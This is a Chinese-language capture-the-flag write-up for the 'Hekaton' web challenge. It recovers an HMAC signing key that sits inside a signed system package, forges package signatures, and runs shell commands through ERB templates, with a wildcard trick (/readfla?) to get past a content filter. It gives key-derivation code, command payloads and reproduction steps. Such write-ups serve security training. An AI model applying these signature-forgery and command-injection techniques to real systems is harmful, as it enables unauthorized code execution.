# SUSCTF@2026 正赛 268 «Hekaton»（Web/Medium 600）完整题解

**flag：`susctf{h3KaTOn73060529860327}`**（29 字节；平台已到账，本场共 12 支队伍解出）

## 0. 一句话定性

**签名密钥就藏在「被签名的工件」自己身上。**
`node-bootstrap` 是唯一被平台签名的系统包，导出它即可拿到它的字节码；而它的字节码里
内嵌了两个常量

```
NODE_RUNTIME_PREF_A = cb0755d3fb038ceb125e7aa0d993b60f
NODE_RUNTIME_PREF_B = 4ce755965430c38118caa931caa2e56c
```

题面对部署的描述是「**在顶层执行这段字节码，把其中的常量装进运行时**」——
这两个 "PREF" 常量恰好就是**签名密钥的两半**：

```
sig = HMAC-SHA256( key = PREF_A ‖ PREF_B (ASCII 串直接拼接),
                   msg = name + "\x00" + bytecode )
```

⇒ 拿到系统包即可**伪造任意包的签名** ⇒ 部署时我们的 ISeq 在**服务进程顶层执行** ⇒ RCE。

## 1. 题面与目标

题号/分值：**268 Hekaton，Web/Medium，600 分**（出题人 Ko1sh1）。
题面原文（关键句加粗）：

```
渲染团队内部上线了 Hekaton，负责把业务方的 ERB 模板预编译成 Ruby 字节码并缓存到各个渲染节点。

控制台提供三件事：
- 模板 —— 登记 ERB 源码，编译为字节码，导出为 .hkt 包；
- 部署 —— 把 .hkt 包推送到本节点激活。节点会先校验包的签名，通过后【在顶层执行这段字节码，
  把其中的常量装进运行时】，完成"预热"，并返回预热结果；
- 激活 —— 系统内置的 node-bootstrap 包在节点开机时由同一机制激活。

这么美丽的 CI/CD 机制，安全性肯定也是相当完美了。
```

> **教训（本题最大的教训）**：这句话里两个信息量极大的点，
> ①「**在顶层执行**」= 部署即在服务进程里 eval ISeq（所以必然能 RCE）；
> ②「**把其中的常量装进运行时**」= bytecode 里的常量会被 node 采纳 ⇒ 那两个 `NODE_RUNTIME_PREF_*`
> 就是"运行时"的东西 ⇒ 它们极可能就是密钥材料。
> **我直到第 7 轮才第一次完整读题面**，一读完立刻破题。**题面是契约、线索优先。**

## 2. 攻击面测绘（12 条真路由 / 全部实测）

| 路由 | 作用 |
|---|---|
| `GET /` `/templates` `/deploy` | 概览 / 模板注册表 / 部署页 |
| `GET /healthz` `/version` | `{"ok":true}` / `{"app":"hekaton","version":"1.4.2","ruby":"3.3.12","engine":"erb"}` |
| `POST /api/templates` | 登记模板（表单 `name`+`src`）→ `{"id":N,"kind":"user","note":"source registered"}` |
| `GET /api/templates` | 列表：`{id,name,kind,has_source,has_bytecode}`（无 sig/bytecode 内容）|
| `POST /templates/:id/compile` | 编译为 ISeq（**一次性**；**忽略传入的 `src`**，只编译模板里存的 src）|
| `GET /templates/:id/export` | 导出 `.hkt` = Ruby Marshal 风格 `{name,src,bytecode,sig}` |
| `POST /deploy/web` | 部署（表单 `package` = `.hkt` 的 base64）→ 验签 → 执行 → 返回预热结果 |

**系统模板 `#0 node-bootstrap`**：`kind=system`、`src=nil`、bytecode 360B（内含
`NODE_RUNTIME_PREF_A/B`、`NODE_RUNTIME_TIER="edge"`）、**sig 非空**（唯一被签名的包）。
用户模板 `#1/#2` 导出 `sig=nil`，部署时：

```
sig=nil    → 400 {"error":"签名包缺少字段"}
sig=垃圾值  → 403 {"error":"forbidden"}
```

## 3. 先做的排除（都带实测判据，别再重走）

| 线 | 结论 |
|---|---|
| signing oracle | **不存在**：`?sign=1/?signed=1/?system=1/?kind=system`、form 传 `sign/signed/kind`、JSON body、注册时 mass-assign `kind=system`、`src` 为 nil 的注册 —— 全部无效（后者回 `400 invalid template`）|
| Marshal gadget | **入口被堵**：`Object.new` 也回「格式错误」而 `Array` 回「结构错误」⇒ 目标不是 `Marshal.load`，而是**手写解析器**（带白名单/结构校验）|
| 重复键/多余键 | ✗ 400「格式错误」（必须恰好 4 个键、无重复）|
| 长度前缀 | 声明长度 ±1 即 400 ⇒ 解析器对长度严格自洽 |
| 名字查模板执行 | ✗ 编译同名影子后部署系统包，预热仍 `edge` ⇒ 执行的是**包内 bytecode** |
| 包内 bytecode ↔ 模板 bytecode 差分 | ✗ 原生格式下等价替换 → 403 ⇒ 验签覆盖**包内** bytecode |
| `src` 污染 / `src` 参与执行 | ✗ 部署不写回模板记录；`<%= raise ... %>` 等四种探针下 `src` 完全不执行 |
| 请求体格式差分 | ✗ form 与 multipart 同路径；JSON / 裸字节 400 |
| 路由面 | ~405 条路径 + 8 种方法全扫，只有上表 12 条；无 schema/签名/发布路由 |
| 路径穿越 / 会话穿越 | ✗ |
| TOCTOU 对撞 | ✗ 60 轮 A/B 并发（合法包 × 我们改过的包）全 miss，B 恒 403 ⇒ 内存内验签 |
| HTML 注释 / 隐藏字段 | ✗ 0 条 |

## 4. 破题过程

### 4.1 关键认知：格式是**作者手写**的

我用标准 Marshal 语义重建的包（字段齐全、自校验可读回）**一律被拒**：

```
400 签名包缺少字段        ← 结构合法但不是"它自己那套帧"
```

对比系统包原文即可看出它自己的帧（每字段都是 `I"<key>" 06 <ivar> T` + 值）：

```
04 08 7b 09
  49 22 09 "name"     06 3a 06 45 54   49 22 13 "node-bootstrap" 06 3b 00 54
  49 22 08 "src"      06 3b 00 54      30                              ← nil
  49 22 0d "bytecode" 06 3b 00 54      22 <len> <ISeq bytes>
  49 22 08 "sig"      06 3b 00 54      22 45 <64 hex>
```

> **可复用结论**：遇到「标准格式被拒」时，**不要重建**，要**以工件自身为模板原位替换字段**
> （key 定位 → 解析它自己的 ivar 帧 → 只换值并修正长度前缀）。我写了
> `native_rebuild.py`（`find_value_span` + `rebuild`），并用「同名重建逐字节一致」自校验。

### 4.2 密钥穷举（912 组合命中）

把系统包 bytecode 里的可见常量提取出来当候选：

* key 候选：`PREF_A/PREF_B/TIER/"node-bootstrap"/"hekaton"/"1.4.2"/"3.3.12"` ×
  {ascii 原文, hex 解码, md5/sha1/sha256, 连接, 异或…} = 76 个
* msg 候选：`name+bc`、`bc+name`、`name+\0+bc`、`name|bc`、`name:bc`、`hex(bc)`、`base64(bc)`、
  `name+len+bc`、JSON 形态… = 12 个

```python
key = PREF_A + PREF_B                      # ASCII 拼接，不解码 hex
msg = name + b"\x00" + bytecode
assert hmac.new(key, msg, sha256).hexdigest() == sig   # 与系统包签名逐字符一致 ✓
```

**自校验通过**（`f794371e13ed4dea…` 全等），并且做了**真机三角验证**：

| 实验 | 内容 | 结果 |
|---|---|---|
| c5 | 系统名 + 系统 bc + 系统 sig | 200 `edge`（基线）|
| c5b | 系统名 + 系统 bc + **我们算的 sig** | **200** ⇒ 真机确认密钥与算法 |
| c1 | **我们名** + 系统 bc + 正确 sig | 200 ⇒ name 无额外限制 |
| c2 | 我们名 + 系统 bc + 系统 sig | 403（对照）|
| c3 | 系统名 + **我们的 bc** + 正确 sig | **500「激活失败」⇒ 验签已通过、代码已执行** |
| c4 | 我们名 + 我们的 bc + 正确 sig | **500** ⇒ 同上 |

### 4.3 出旗

```erb
<% `cat /flag /flag.txt /readflag 2>/dev/null; id` %>      ← 回显 uid=1000(app)
```
`/flag` 是 `-r-------- 1 root root 29`（root 专属），根目录另有 setuid `/readflag`：

```
<%= `/readflag` %>        → 403   ← 包里出现 "readflag" 字面量会被内容过滤
<%= `/readfla?` %>        → 200   ← shell 通配符绕过 ⇒ 预热回显 = flag
```

最终回显（`exp/flag_page.html`）：

```html
<pre class="console-body mono">susctf{h3KaTOn73060529860327}</pre>
```

**字节级双校验**：29 字节 == `ls -la /` 中 `/flag` 的 `size=29` ✓；
hex `7375736374667b68334b61546f6e37333036303532393836303332377d` ✓
（`/flag` 无尾换行，setuid 助手原样输出）。

## 5. 复现步骤（一条龙）

```bash
# 0) 开容器、起 WSRX 桥（≤3 并发，防 429/502）
node rotate.mjs 268 3000
node wsrx-httpd.mjs <token> 3000 18099

# 1) 导出系统包 → 提取 PREF_A/PREF_B → 复算签名自校验
python EXPLOIT_268.py            # 含自校验，密钥不符会自己停下

# 2) 注册攻击模板、编译、导出 ISeq、原生格式重建包、部署
python BYPASS_268.py             # → 200 + 回显 susctf{...}
python verify_flag.py            # 字节级核对
```

脚本清单（`exp/seusus-ctf/268-Hekaton/exp/`）：
`native_rebuild.py`（原生格式重建器，可复用）· `EXPLOIT_268.py`（密钥推导+自校验）·
`rule_probe.py`（真机验签规则判别）· `FINAL_268.py` · `BYPASS_268.py`（通配符绕过滤）·
`verify_flag.py`（字节级校验）· `decisive_native_patch.py`（等价替换 →403 的反证）。

## 6. 可复用打法（已同步进手法库）

1. **签名题先问一句：密钥材料会不会就在被签名的工件里？** 把工件的可见常量（hex 串、版本号、
   应用名、tier 值）全提取出来当 key 候选，把 `name/bytecode` 的各种拼接与编码当 msg 候选，
   离线穷举几百组合，**用"能复现官方签名"做判据**。
2. **真机三角验证**：基线 / 对照 / 变量三件套（c5、c2、c3）能一次性把"验签规则"钉死——
   尤其 403↔500 的差别暴露了「验签已过、执行失败」这一层。
3. **手写格式题别重建，原位打补丁**；并用"同名重建字节一致"自校验。
4. **内容过滤器用通配符/间接引用绕**（`/readfla?`、`$(printf ...)`、`sh -c`）。
5. **题面先读完**（本题的 ①②两条线索都在题面里）。
6. **平台自带的"系统内置包"往往就是密钥/模板的金矿**：它必须自证可用，所以它携带了验证所需的一切。

## 7. 时间线（本题为什么拖了这么久）

7 轮子代理 + 我自己的多轮实验，全部集中在「找 sink（反序列化 gadget / 路由 / 穿越）」上——
但作者**根本没有留 gadget**（手写解析器 + 白名单）。真正的洞在**密码学层**：
签名密钥来自被签名的工件本身。**下次遇到"验签 + 执行"型题，先花 10 分钟做密钥推导的
可行性判断，再决定要不要去挖 sink。**
